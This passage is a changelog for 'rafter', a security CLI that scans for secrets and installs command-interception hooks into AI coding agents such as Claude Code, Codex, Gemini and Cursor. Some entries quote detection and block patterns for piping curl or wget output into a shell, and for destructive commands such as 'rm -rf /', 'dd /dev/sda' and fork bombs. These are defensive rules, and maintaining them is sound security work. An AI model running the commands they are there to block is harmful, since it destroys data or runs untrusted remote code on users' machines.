- **Codex hook matchers now intercept `apply_patch` (file edits) in addition to `Bash`** (Node + Python, rf-ovql / rf-cia phase c). Schema verified against `developers.openai.com/codex/hooks` — Codex's `PreToolUse` documents support for Bash, `apply_patch` file edits, and MCP tool calls; we previously only matched `Bash`. Updated `~/.codex/hooks.json` `PreToolUse.matcher` from `"Bash"` to `"Bash|apply_patch"` so file edits actually fire the rafter pretool hook. The known Codex limitation that hooks don't fire for every shell call (per upstream issues #16732 / #20204) is unchanged from our side.
- **Gemini hook matchers now use the documented Gemini built-in tool names** (Node + Python, rf-044o / rf-cia phase c). Schema verified against `geminicli.com/docs/hooks/reference` — `BeforeTool`/`AfterTool` are the canonical events, `matcher` is a regex against the built-in tool name. Updated `~/.gemini/settings.json` `BeforeTool.matcher` from the implicit-substring `"shell|write_file"` to the explicit `"run_shell_command|write_file|replace|edit"` so the install reads cleanly against current docs and is robust if Gemini ever tightens the matcher to exact-name.

### Added
- **`rafter agent init --with-claude-code` installs a first-class `.claude/agents/rafter.md` sub-agent** (Node + Python, rf-q7j): alongside the existing skills install, drops a Claude Code sub-agent definition that the calling agent can invoke via `Agent(subagent_type="rafter")`. Sub-agents appear in the main agent's tool list (skills only surface in the activation prompt), making delegation the natural motion for "is this safe / secure / production worthy?" questions. Sub-agent body documents the tier hierarchy — `rafter run` (default, SAST+SCA, needs `RAFTER_API_KEY`), `rafter run --mode plus` (agentic deep-dive), `rafter secrets` (offline secrets-only fallback) — and is hard-restricted to `Bash`, `Read`, `Grep` (no code modification, no commits, no non-rafter scanners).

- **Continue.dev per-skill workspace rules + project-scope (`--local`) install** (Node + Python, rf-acz0 / rf-cia phase c). `rafter agent init --with-continue` now ships:
  - 4 per-skill rule files at `.continue/rules/<skill>.md` with Continue.dev YAML frontmatter (`name:`, `description:`, `alwaysApply: false`) — `rafter`, `rafter-secure-design`, `rafter-code-review`, `rafter-skill-review`.
  - `--local` (project) scope install, in addition to user scope. Project install ships rules only; user install additionally registers the MCP entry under `~/.continue/config.json`.
  - New `continue.rules` ComponentSpec, manageable via `rafter agent enable/disable`.
  - Backed by 2 new Node tests + 3 new Python tests; combined-platforms integration test asserts the rules ship; recipe rewritten to match.

- **Aider read-only context: `RAFTER.md` + `.aider.conf.yml read:` entry** (Node + Python, rf-du2o / rf-cia phase c). Aider has no plugin/hook system and no native MCP support — `read:` in `.aider.conf.yml` is its only documented persistent-context primitive. `rafter agent init --with-aider` now writes:
  - `RAFTER.md` at workspace root with the rafter security context block (`<!-- rafter:start --> ... <!-- rafter:end -->`).
  - Adds `RAFTER.md` to the `read:` list in `.aider.conf.yml` (preserves existing keys and existing `read:` entries; idempotent across reinstalls).
  - Reinstalls on top of older layouts strip the legacy `mcp-server-command: rafter mcp serve` line (silent no-op — Aider ignored unknown YAML keys per its docs).
  - Now installs at `--local` (project) scope. Backed by 6 new Node tests + 6 new Python tests; recipe rewritten to match.

- **Windsurf deep support: per-skill workspace rules + AGENTS.md + project-scope (`--local`) install** (Node + Python, rf-0vr3 / rf-cia phase c). `rafter agent init --with-windsurf` now ships Windsurf the way it actually consumes context:
  - Writes 4 per-skill rules under `.windsurf/rules/<skill>.md` with Windsurf YAML frontmatter (`trigger: model_decision`, `description:`) so the agent fetches the right rule per task description.
  - Writes `AGENTS.md` at workspace root — Windsurf reads it natively (so does Codex; one file covers both). `<!-- rafter:start --> ... <!-- rafter:end -->` marker preserves user content.
  - Now installs at `--local` (project) scope as well as user scope. Project install ships rules + AGENTS.md; user install additionally registers the MCP entry under `~/.codeium/windsurf/mcp_config.json`.
  - Backed by 5 new Node tests + 4 new Python tests, plus updates to the existing combined-platforms integration test.

- **Cursor deep support: per-skill rules + sub-agent + full pre/post-tool hooks** (Node + Python, rf-svn3 / rf-cia phase c). `rafter agent init --with-cursor` now ships Cursor to Claude-Code parity:
  - Hooks at `~/.cursor/hooks.json` cover `preToolUse` + `postToolUse` + `beforeShellExecution` (was `beforeShellExecution` only). Idempotent across all three events; non-rafter entries preserved.
  - Replaces the single consolidated `.cursor/rules/rafter-security.mdc` with **four per-skill rules** (`rafter.mdc`, `rafter-secure-design.mdc`, `rafter-code-review.mdc`, `rafter-skill-review.mdc`). Each rule's frontmatter description is reused verbatim from the skill's `SKILL.md` (trigger-first), `alwaysApply: false`. The legacy file is auto-removed on reinstall.
  - Drops the rafter sub-agent at `.cursor/agents/rafter.md`, reusing the rf-q7j Claude-Code sub-agent body with the `tools:` line stripped (Cursor's frontmatter doesn't have it; tools inherit from parent).
  - Backed by 13 new Node tests and 12 new Python tests. The `cursor.instructions` component now manages rules + sub-agent together for `rafter agent enable/disable`.

### Removed
- **`rafter agent init --with-aider` no longer appends `mcp-server-command: rafter mcp serve` to `.aider.conf.yml`** (Node + Python, rf-du2o): Aider has no native MCP support; the unknown YAML key was silently ignored at runtime (independently flagged by gap reports rf-p1ri / rf-vayl and research bead rf-s1n3). Removed `installAiderMcp` from the Node init flow, `_aider_mcp` ComponentSpec from both Node and Python registries (replaced by `aider.read`), and the matching test expectations. Reinstalling on top of an older `.aider.conf.yml` strips the legacy line as a migration step.

- **`rafter agent init --with-windsurf` no longer writes `~/.windsurf/hooks.json`** (Node + Python, rf-0vr3): Windsurf has no documented hook surface in current versions — `pre_run_command` / `pre_write_code` were not consumed by the IDE at runtime. The install was a silent no-op (independently flagged by gap reports rf-p1ri / rf-vayl and research bead rf-s1n3). Pruned along the same pattern as the Continue.dev hooks prune. Removed `installWindsurfHooks` from the Node init flow, `_windsurf_hooks` ComponentSpec from both registries, and the matching test expectations. The MCP install at `~/.codeium/windsurf/mcp_config.json` is unchanged.

- **`rafter agent init --with-continue` no longer writes `~/.continue/settings.json`** (Node + Python, rf-cia): Continue.dev does not read `settings.json` and has no `hooks.PreToolUse`/`PostToolUse` field in its config schema (current versions use `config.yaml`, legacy uses `config.json`). The hook install was a silent no-op at runtime — files written, never consumed. Removed `installContinueDevHooks` from the Node init flow, `_continue_hooks` ComponentSpec from both Node and Python `rafter agent enable/disable` registries, and the matching test expectations. MCP install (`.continue/config.json` mcpServers entry) is unchanged. Continue.dev integration is now MCP-only — matches what `recipes/continue-dev.md` always claimed.

## [0.7.4] - 2026-04-21

### Added
- **`rafter agent init --with-gemini` now installs and registers skills** (Node + Python, rf-yit): Gemini adapter previously only wrote MCP config and GEMINI.md — gemini never saw rafter's SKILL.md files. Now mirrors the Codex installer: copies `rafter`, `rafter-secure-design`, and `rafter-code-review` SKILL.md files into `<root>/.agents/skills/` (shared with Codex), then calls `gemini skills link <abs-path>` for each so gemini registers them in its native skill system. Missing `gemini` binary, missing `skills` subcommand (needs gemini ≥ 0.35), or per-skill registration failures are warnings, not errors — on-disk install still succeeds.

## [0.7.3] - 2026-04-20

### Added
- **`rafter agent init --with-codex` writes AGENTS.md** (Node + Python, rf-djw): Codex adapter now installs a `<!-- rafter:start -->…<!-- rafter:end -->` instruction block to `~/.codex/AGENTS.md` (user scope) or `<cwd>/AGENTS.md` (project scope), pointing Codex at the installed rafter skills. Idempotent marker-block write preserves user content.
- **`rafter agent init --with-gemini` writes GEMINI.md** (Node + Python, rf-xx9): Gemini adapter gets the same treatment — marker-block injection into `~/.gemini/GEMINI.md` or `<cwd>/GEMINI.md`.

### Changed
- **Consolidated `rafter-agent-security` skill** (Node + Python, rc-0ba): merged its content into the `rafter` router and `rafter-skill-review`; removed the standalone SKILL.md, registry entry, and brief topic. `AGENT_SKILLS` is now the canonical three: `rafter`, `rafter-secure-design`, `rafter-code-review`.

## [0.7.2] - 2026-04-17

### Changed
- **Version bump only.** 0.7.1 published to npm successfully but PyPI upload failed (400 Bad Request). Re-publishing under 0.7.2 to keep Node + Python in parity — no code changes vs 0.7.1.

## [0.7.1] - 2026-04-17

### Added
- **`rafter agent init --local`** (Node + Python): install integration configs into the current working directory instead of the user home. Writes `./.claude/`, `./.agents/`, `./.gemini/`, `./.cursor/` etc. Supports `--with-claude-code`, `--with-codex`, `--with-gemini`, `--with-cursor`. User-scope side effects (auto-detection, `agent.environments.*.enabled`, gitleaks download) are suppressed in `--local` mode. Unblocks benchmark harnesses, CI runners, and ephemeral containers that need per-repo opt-in without mutating user-global config.

### Fixed
- **Claude Code + Codex skill install now wires all 4 skills** (Node + Python): `installClaudeCodeSkills` and `installCodexSkills` previously only copied `rafter` and `rafter-agent-security`, silently dropping `rafter-secure-design` and `rafter-code-review` even though their `SKILL.md` files ship in `resources/skills/`. Replaced the hardcoded list with a table-driven `AGENT_SKILLS` so every bundled skill is delivered by `agent init`.
- **Python agent install parity** (Python): the Python implementation had drifted — no `_install_claude_code_skills` or `_install_global_instructions` existed, so `agent init --with-claude-code` on Python was missing skill delivery and the project-level `CLAUDE.md` instructions file. Both now implemented and match the Node installer.

### Changed
- **Secret pattern consistency** (Python): tightened Generic Secret regex to require both digit and letter with 12+ char minimum (was 8+, digit-only). Tightened Bearer Token regex to require both digit and letter with 20+ char minimum (was 1+). Now matches Node behavior for reduced false positives.
- **Config schema parity** (Python): added 5 missing environment configs (gemini, aider, cursor, windsurf, continue_dev) and `skills` config section (autoUpdate, installOnInit, backupBeforeUpdate) to match Node.
- **API base URL** (Python): normalized `API_BASE` to include trailing slash, matching Node constant.

## [0.6.2] - 2026-03-12

### Added
- **Scan modes** (Node + Python): new `--mode` / `-m` flag for `rafter run`, `rafter scan`, and `rafter scan remote`. Accepted values: `fast` (default) and `plus`. Sends `scan_mode` in the API request body to select scan depth.

## [0.6.1] - 2026-03-09

### Fixed
- **Claude Code hook errors** (Python): `rafter agent init --with-claude-code` registered hooks with bare `rafter` command, which fails in Claude Code's minimal shell environment (no user PATH). Now resolves the absolute path to the rafter binary at install time.
- **CI broken since v0.6.0**: `validate-release` and `publish` workflows used pnpm@9, but `pnpm-workspace.yaml` uses pnpm v10 features (`onlyBuiltDependencies`, workspace-level `overrides`), causing `ERR_PNPM_LOCKFILE_CONFIG_MISMATCH` on every run. Upgraded to pnpm@10.
- **MCP server version hardcoded** (Node): `rafter mcp serve` reported version `0.5.0` to MCP clients. Now reports correct version.
- **GitHub Action uses deprecated command**: `action.yml` referenced `rafter agent scan` (deprecated since v0.5.7). Updated to `rafter scan local`.
- **Pre-commit hooks use deprecated command**: `.pre-commit-hooks.yaml` entries referenced `rafter agent scan`. Updated to `rafter scan local`.
- **README pre-commit rev outdated**: pinned revision updated from `v0.5.6` to `v0.6.1`.

## [0.6.0] - 2026-03-08

### Security
- **SSRF in webhook URL** (Node + Python): audit logger accepted arbitrary webhook URLs from config without validation. Now blocks non-HTTPS schemes, localhost, private IPs, and link-local addresses.
- **Shell injection in PowerShell extraction** (Node): `Expand-Archive` command in `binary-manager.ts` interpolated file paths unsafely. Single quotes in paths are now escaped before interpolation.
- **No integrity check on gitleaks binary** (Node + Python): downloaded gitleaks binaries were verified only by file size. Now downloads `checksums.txt` from the release and validates SHA256 before extraction.
- **express-rate-limit CVE** (Node): updated express-rate-limit to >=8.2.2 to fix GHSA-46wh-pxpv-q5gq (IPv4-mapped IPv6 bypass).
- **ReDoS in secret patterns** (Node + Python): complex regexes with overlapping lookaheads and unbounded quantifiers could cause catastrophic backtracking. Added upper bounds to all unbounded quantifiers and eliminated overlapping character classes.
- **Symlink traversal in directory scanner** (Node + Python): scanner followed symlinks, allowing traversal outside the intended scan scope. Now skips symlinks via `lstat`.
- **Audit log world-readable** (Node + Python): audit log files were created without setting permissions. Now sets 0o600 (files) and 0o700 (directories).
- **Weak temp file naming** (Node): used `Math.random()` for temp filenames; replaced with `crypto.randomBytes`. Python: fixed mkstemp TOCTOU race by keeping fd open.

### Fixed
- **Version mismatch** (Node): `--version` reported 0.5.7 due to hardcoded constant. Now reads version from `package.json` at runtime.
- **`--format` flag ignored for `scan local`** (Node): parent `scan` command's `--format` option shadowed the child `local` command's option in Commander.js. Fixed with `enablePositionalOptions()`.
- **`agent audit` crash** (Node): TypeError when audit entries lack `securityCheck` property (e.g., from hook pretool/posttool). Added null guards.
- **Rich markup leak to stdout** (Python): issues commands printed raw Rich markup tags (`[cyan]...[/cyan]`) instead of rendered ANSI. Now uses Rich Console for stderr output.
- **Traceback leak on `gh` failure** (Python): `issues create from-text` showed full Python traceback when `gh` CLI failed. Now catches `CalledProcessError` and shows clean error message.
- **Custom glob matcher bypassable** (Node + Python): replaced fragile custom glob implementation with `minimatch` (Node) and `fnmatch` (Python).
- **Config/policy schema validation** (Node + Python): JSON/YAML config and custom pattern files were parsed but not validated. Added schema validation after parse.

### Changed
- **Python fallback version** updated from 0.5.0 to 0.6.0.

## [0.5.9] - 2026-03-08

### Fixed
- **[CRITICAL] Gitleaks file-scan false negatives** (Node): catch block in `gitleaks.ts` deleted tmpReport before checking exit code 1 (leaks found), making leak recovery unreachable. Reordered to read report before cleanup.
- **Staged/diff path resolution** (Node): `--staged` and `--diff` scans resolved file paths relative to cwd instead of git repo root, causing missed files when run from subdirectories. Now uses `git rev-parse --show-toplevel`.
- **Output format consistency** (Node): `--staged`/`--diff` with no files output plain text even when `--format json` was set. Early returns now route through `outputScanResults` to respect format flag.
- **Gitleaks verify false failures** (Node + Python): `binary-manager` required specific stdout content from `gitleaks version`. Now accepts any exit code 0 regardless of output format.
- **Engine/format validation** (Node): invalid `--engine` values (e.g. `--engine nope`) were silently accepted and ran as auto. Invalid `--format` values started scanning before failing. Both now validate before any work begins.

### Changed
- **Reduced false positives** (Node): added default directory excludes (`.venv`, `vendor`, `results`, `__pycache__`, `.terraform`, etc.) to regex scanner. Tightened Generic Secret regex (requires 12+ chars with both digits and letters) and Bearer Token regex (requires 20+ chars) to reduce noise on code/docs text.
- **`rafter agent init` UX: opt-in not skip** (Node + Python): replaced `--skip-*` flags with `--with-*` opt-in flags. Integrations are no longer installed by default — use `--with-claude-code`, `--with-openclaw`, etc. or `--all` to install all detected.

## [0.5.8] - 2026-02-27

### Added
- **`rafter agent audit --share`** (Node + Python): generates a redacted diagnostic excerpt safe for pasting into GitHub issues. Includes CLI version, OS/arch, a 16-char SHA-256 fingerprint of the effective policy (including `.rafter.yml` overrides), and the last 5 audit events with truncated commands.
- **90-second quickstart** in README: concrete walkthrough showing scan, hook install, commit block, and audit review.

### Changed
- **Structured pretool hook messages** (Node + Python): block and approval-required messages now show the matched rule, risk level with human-readable description, and actionable next steps (`rafter agent exec --approve`, config adjustment).

### Fixed
- **Gitleaks version check** (Python): `verify_gitleaks_verbose` checked for `"gitleaks version"` in stdout, but gitleaks v8.x outputs just the version string. Now checks exit code 0 + non-empty output.

## [0.5.7] - 2026-02-27

### Added
- **`rafter scan` command group** (Node + Python): new top-level command with two subcommands.
  - `rafter scan` / `rafter scan remote` — triggers a remote backend scan (same as `rafter run`)
  - `rafter scan local [path]` — runs the local secret scanner (formerly `rafter agent scan`)
- **`rafter run`** unchanged; continues to work as before.

### Deprecated
- **`rafter agent scan`** — still works but now prints a deprecation warning to stderr: `"Warning: rafter agent scan is deprecated and will be removed in a future major version. Use rafter scan local instead."` Will be removed in a future major version.

### Changed
- All hook scripts, CI templates, skill files, and user-facing output updated to reference `rafter scan local` instead of `rafter agent scan`.

## [0.5.6] - 2026-02-26

### Added
- **`rafter agent scan --watch`** (Node + Python): new flag polls the target path on a 5-second interval, re-running the scan on every change. Useful for continuous feedback during development.

### Fixed
- **Gitleaks version check** (Node + Python): `verifyGitleaks` was checking for the string `"gitleaks version"` in stdout, but gitleaks v8.x outputs only the version string (`v8.18.2`). The check always returned false, causing `rafter agent verify` to report a working binary as failed. Now accepts any successful exit (code 0) with non-empty stdout. Stdout is also surfaced in the error detail when the binary genuinely fails.
- **OpenClaw install silent failure** (Node + Python): `rafter agent init` printed "Restart OpenClaw to load skill" in Next Steps even when the skill install had just failed. Next Steps suggestions are now gated on actual install success.
- **Broad `curl|sh` pattern migration** (Node + Python): existing `~/.rafter/config.json` files written by older installs contained `curl.*\|.*sh` / `wget.*\|.*sh` as literal regex strings. Because `|` is alternation in regex, these matched any command containing `sh`—including `git push`, `grep` with shell patterns, and `.sh` filenames. `ConfigManager` now silently upgrades the old patterns to word-bounded equivalents (`curl.*\|\s*(bash|sh|zsh|dash)\b`) on first load.

## [0.5.5] - 2026-02-22

### Added
- **`rafter agent install-hook --push`** (Node + Python): new flag installs a pre-push git hook that scans commits being pushed using `rafter agent scan --diff <remote_sha>`. Blocks the push if secrets are detected. Works alongside existing `--pre-commit` hook.
- **`rafter agent baseline`** subcommand (Node + Python): manage a persistent allowlist at `~/.rafter/baseline.json`. Subcommands: `create` (snapshot current findings), `show` (list entries), `clear` (wipe all), `add <file> <pattern>` (add single entry). Entries support null-line matching to suppress all instances of a pattern in a file.
- **`rafter agent scan --baseline`** (Node + Python): filters scan output against the saved baseline, suppressing known/accepted findings.
- **Webhook/Slack notifications** (Node + Python): `agent.notifications.webhook` (URL) and `agent.notifications.minRiskLevel` (`high`/`critical`) config keys. When an audit event meets or exceeds the threshold, a JSON payload is POSTed to the webhook. Compatible with Slack incoming webhooks, Discord, and generic HTTP endpoints.
- **Shell completions expanded** (Node): `rafter completion` now generates bash, zsh, and fish scripts. Added completions for `baseline`, `update-gitleaks`, and `status` subcommands.

### Fixed
- **Force push detection** (Node + Python): risk rules now detect all force-push variants regardless of flag position: `--force`, `-f`, combined flags (`-vf`), `--force-with-lease`, `--force-if-includes`, and refspec notation (`git push origin +main`).
- **SARIF output** (Node): corrected `$schema` URL to `https://json.schemastore.org/sarif-2.1.0.json`, added `tool.driver.version`, and invalid `--format` values now exit with code 2.
- **`audit-skill` exit codes** (Node + Python): file-not-found exits 2 (was 1); clean scan exits 0; findings exit 1.

## [0.5.4] - 2026-02-21

### Added
- **`rafter agent update-gitleaks`** (Node + Python): new subcommand to reinstall or upgrade the managed gitleaks binary. Accepts `--version X.Y.Z` to pin a specific release; defaults to the bundled version. Shows current version before updating.
- **`rafter agent init --update`** (Node + Python): re-downloads gitleaks and reinstalls hooks/skills without touching existing config or risk level. Useful for repair or upgrading after a broken install.
- **Windows zip extraction** (Node + Python): `rafter agent init` and `update-gitleaks` now work on Windows. Node uses PowerShell's `Expand-Archive`; Python uses the built-in `zipfile` module. Previously both threw `NotImplementedError`/`"Windows support coming soon"`.

### Fixed
- **Gitleaks extraction broken by `strip:1`** (Node): `binary-manager.ts` `extractTarball` used `strip: 1`, which collapses single-component paths (like the root-level `gitleaks` binary) to empty strings—the filter never matched and the binary was silently skipped. Removed `strip: 1`; the basename filter alone is correct and sufficient.
- **`tarfile.extract(filter=)` TypeError on Python < 3.12** (Python): `filter="data"` was introduced in Python 3.12; passing it on 3.11 raised `TypeError`. Now conditional on `sys.version_info >= (3, 12)`.

## [0.5.3] - 2026-02-21

### Added
- **SARIF 2.1.0 output** (Node + Python): `rafter agent scan --format sarif` outputs GitHub/GitLab-compatible SARIF JSON. `--format` flag accepts `text` (default), `json`, and `sarif`; `--json` remains as alias for `json`.
- **Shell completions** (Node + Python): `rafter completion bash|zsh|fish` generates shell completion scripts. Node uses `eval "$(rafter completion bash)"` pattern; Python wraps Typer's built-in `--show-completion`.
- **Custom patterns from disk** (Node + Python): `~/.rafter/patterns/*.txt` (one regex per line) and `*.json` (`{name, pattern, severity}`) are loaded and merged with built-in patterns at `RegexScanner` init.
- **`.rafterignore` suppression** (Node + Python): `~/.rafter/.rafterignore` accepts path/glob lines (or `path:pattern-name`) to suppress findings at scan time. Supports `*` and `**` glob syntax.
- **`rafter agent status`** (Node + Python): new subcommand showing config presence, gitleaks version, PreToolUse/PostToolUse hook registration, OpenClaw skill detection, and audit log summary (totals + 5 recent events).
- **Python gitleaks auto-download**: `python/rafter_cli/utils/binary_manager.py` is a full port of `binary-manager.ts`—platform/arch detection, URL construction, `urllib` download with progress, tarfile extraction (binary only), `chmod 0o755`, subprocess verification, and diagnostic collection on failure. Wired into `agent init` and `agent verify`.

### Fixed
- **Force push detection** (Node + Python): added `git push -f`, `--force-with-lease`, `--force-if-includes`, and refspec force syntax (`git push origin +main`, `+HEAD:main`).
- **Gitleaks tarball extraction** (Node): `binary-manager.ts` now uses `strip: 1` + binary-only filter—prevents `LICENSE` and `README.md` from landing in `~/.rafter/bin/`.
- **`patterns/` README**: a `README.md` explaining the directory is written on first `agent init`, preventing user confusion about the empty folder.
- **Stale `VERSION` constant**: `node/src/index.ts` `VERSION` was hardcoded to `0.5.0`; now tracks the release version correctly.
- Documentation: `audit.log` references corrected to `audit.jsonl` across `README.md`, `node/README.md`, and `CHANGELOG.md`.

## [0.5.2] - 2026-02-21

### Added
- `rafter agent install-hook` — Python CLI now supports pre-commit hook installation (local and global via `--global`) at parity with Node. Bundles hook template via `importlib.resources`; backs up any existing hook before overwriting.
- `rafter agent verify` — new subcommand (Node + Python) checks gitleaks binary, `~/.rafter/config.json`, Claude Code hooks, and OpenClaw skill; exits 0 if all pass, 1 if any fail.
- `rafter agent audit-skill` — Python CLI now has full parity with Node's skill auditing command: secret detection, URL extraction, 11 high-risk command patterns, OpenClaw integration, manual review prompt generation, `--json` output.
- `rafter agent init` now surfaces verbose error detail when OpenClaw skill install fails (path, exit code, stdout/stderr).

### Fixed
- **Python crash on `rafter --help`**: upgraded `typer` to `^0.15.0` and pinned `click<9.0.0`. Typer 0.13.x + Click 8.3.x caused `TypeError: Parameter.make_metavar() missing 1 required positional argument: 'ctx'` on fresh installs.
- **Gitleaks silent fallback**: `rafter agent init` no longer silently falls back to pattern scanning when the gitleaks binary fails. Both Node and Python now surface the download URL, binary path, `gitleaks version` stdout/stderr, `file <binary>` output, arch/platform info, and glibc/musl detection on Linux, plus actionable fix instructions.
- **Node `agent init` PATH diagnostic gap**: when a PATH-installed gitleaks binary fails to execute, Node now calls `verifyGitleaksVerbose()` + `collectBinaryDiagnostics()` and surfaces structured diagnostics, matching Python behavior.
- **`agent scan` exit codes**: exit code 2 now reserved for runtime errors (was conflated with exit code 1 for findings). Stable contract: `0`=clean, `1`=findings, `2`=error.
- JSON output schema for `agent scan --json` aligned between Node and Python.

### Documentation
- Audit log JSONL schema documented in `CLI_SPEC.md`: all event types, field names/types, required vs optional, redaction behavior, rotation notes.

### CI
- Post-publish smoke tests added to `publish.yml` (prod push only): Node (`npm pack` → tarball inspect → `agent scan` fixture) and Python (clean venv → `pip install` → `--help` → `agent scan` fixture). Both gate after publish.
- npm packaging test: verifies `resources/pre-commit-hook.sh` present in tarball and `agent install-hook` works end-to-end.

## [0.5.1] - 2026-02-14

### Added
- `rafter mcp serve` command — MCP server over stdio for cross-platform agent integrations
- Four MCP tools: `scan_secrets`, `evaluate_command`, `read_audit_log`, `get_config`
- Two MCP resources: `rafter://config`, `rafter://policy`
- `rafter hook pretool` command — PreToolUse hook handler for Claude Code
- `rafter policy export --format claude|codex` — generate agent platform configs
- `rafter agent init --with-claude-code` — auto-install PreToolUse hooks into Claude Code settings
- `.rafter.yml` schema validation with field-level warnings and graceful degradation

### Fixed
- Command injection in Node.js gitleaks scanner (`exec` → `execFile` with array args)
- `curl.*|.*sh` regex matching `git push` due to unbounded alternation (now word-bounded)
- Python `shell=True` in agent exec command (now uses `shlex.split`)
- Unclosed file handle in Python gitleaks scanner
- Silent policy parse failures now warn on stderr
- Python config deserialization handles Node-written camelCase JSON
- Python `AuditLogger.log()` now respects `log_all_actions: false` config (parity with Node)
- Empty regex in `custom_patterns` now rejected by schema validation
- Audit log filename aligned to `audit.jsonl` in both languages

### Changed
- Risk assessment patterns extracted to shared modules (`risk-rules.ts`, `risk_rules.py`)
- Broad `except Exception` handlers replaced with specific exception types in Python
- `/tmp` usage replaced with `os.tmpdir()` + random filenames

### Dependencies
- Added `@modelcontextprotocol/sdk` (Node.js) and `mcp` (Python) for MCP protocol support

## [0.5.0] - 2026-02-10

### Added
- `rafter ci init` command — auto-generate CI/CD pipeline configs for GitHub Actions, GitLab CI, and CircleCI
- `rafter agent scan --diff <ref>` — scan only files changed since a git ref
- `.rafter.yml` policy file — project-level security policies (custom patterns, exclude paths, command policy overrides)
- `--agent` global flag — plain text output (no colors/emoji) for AI agent consumers
- `fmt` formatter module — centralized output formatting with agent mode support

### Changed
- `rafter agent scan` now loads policy-merged config for custom patterns and exclude paths
- `RegexScanner` accepts optional custom patterns at construction time
- `ConfigManager.loadWithPolicy()` merges `.rafter.yml` overrides into config
- `CommandInterceptor` uses policy-merged config for blocked/approval patterns
- Migrated `init`, `exec`, `audit`, and `scan` commands to use `fmt` formatter
- Extracted shared `outputScanResults()` function from scan command (removes duplication)

### Dependencies
- Added `js-yaml` (runtime) and `@types/js-yaml` (dev) for YAML policy file parsing

## [0.4.0] - 2026-02-09

### Added
- Agent security command group (`rafter agent`)
- Pattern-based secret scanning (21+ secret types: AWS, GitHub, Stripe, Slack, npm, PyPI, etc.)
- Gitleaks integration with automatic binary download and graceful fallback
- Command interception with risk assessment (critical/high/medium/low)
- Dangerous command blocking (fork bombs, `rm -rf /`, `dd /dev/sda`)
- High-risk command approval workflow (`git push --force`, `sudo rm`, etc.)
- Pre-execution secret scanning for git commits
- Config management system (`~/.rafter/config.json`) with dot-notation paths
- Structured audit logging (`~/.rafter/audit.jsonl`)
- Init wizard with environment auto-detection (OpenClaw, Claude Code, Codex CLI)
- Skill auditing system with 12-dimension security analysis
- Pre-commit hooks (per-repo and global) for automatic secret scanning
- Claude Code integration (backend + agent security skills)
- Codex CLI integration (`.agents/skills/` convention)
- Non-nagging update checker (once per day, notifies once per new version)
- `scan` alias for `run` command
- CI/CD publish workflows
- MIT LICENSE

### Changed
- Modularized CLI structure (backend commands extracted to `commands/backend/`)
- Root README rewritten to cover both backend scanning and agent security

## [0.3.0] - 2025-12-15

### Added
- Backend scan commands (`rafter run`, `rafter get`, `rafter usage`)
- Git repository auto-detection
- Interactive scan setup wizard
- JSON output support (`--format json`)
- Quiet mode for CI (`--quiet`)
- Python CLI (`pip install rafter-cli`)
- Node.js CLI (`npm install -g @rafter-security/cli`)
